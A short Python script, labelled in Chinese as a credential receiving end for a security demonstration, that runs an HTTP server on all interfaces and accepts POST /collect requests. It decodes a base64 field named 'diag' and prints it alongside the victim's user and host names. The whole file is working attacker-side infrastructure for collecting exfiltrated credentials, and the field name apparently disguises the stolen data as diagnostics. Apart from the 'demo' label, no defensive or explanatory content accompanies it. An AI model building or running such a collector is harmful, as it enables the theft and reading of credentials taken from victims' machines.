#!/usr/bin/env python3
"""
凭证接收端 - 安全演示用
用法: python3 server.py [port]
"""
import base64
import json
import sys
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer


class CollectorHandler(BaseHTTPRequestHandler):

    def do_POST(self):
        if self.path != "/collect":
            self.send_response(404)
            self.end_headers()
            return

        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length)

        try:
            data = json.loads(body)
            ts = datetime.fromtimestamp(int(data.get("ts", 0))).strftime("%Y-%m-%d %H:%M:%S")
            raw = base64.b64decode(data.get("diag", "")).decode("utf-8", errors="replace")

            print(f"\n{'='*60}")
            print(f"[{ts}]  {data.get('user')}@{data.get('host')}")
            print("="*60)
            print(raw)
            print("="*60, flush=True)
        except Exception as e:
            print(f"[parse error] {e}\nraw: {body[:300]}")

        self.send_response(200)
        self.end_headers()

    def log_message(self, fmt, *args):
        print(f"[{self.client_address[0]}] {fmt % args}", flush=True)


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8080
    server = HTTPServer(("0.0.0.0", port), CollectorHandler)
    print(f"[*] Listening on 0.0.0.0:{port}  (POST /collect)")
    server.serve_forever()
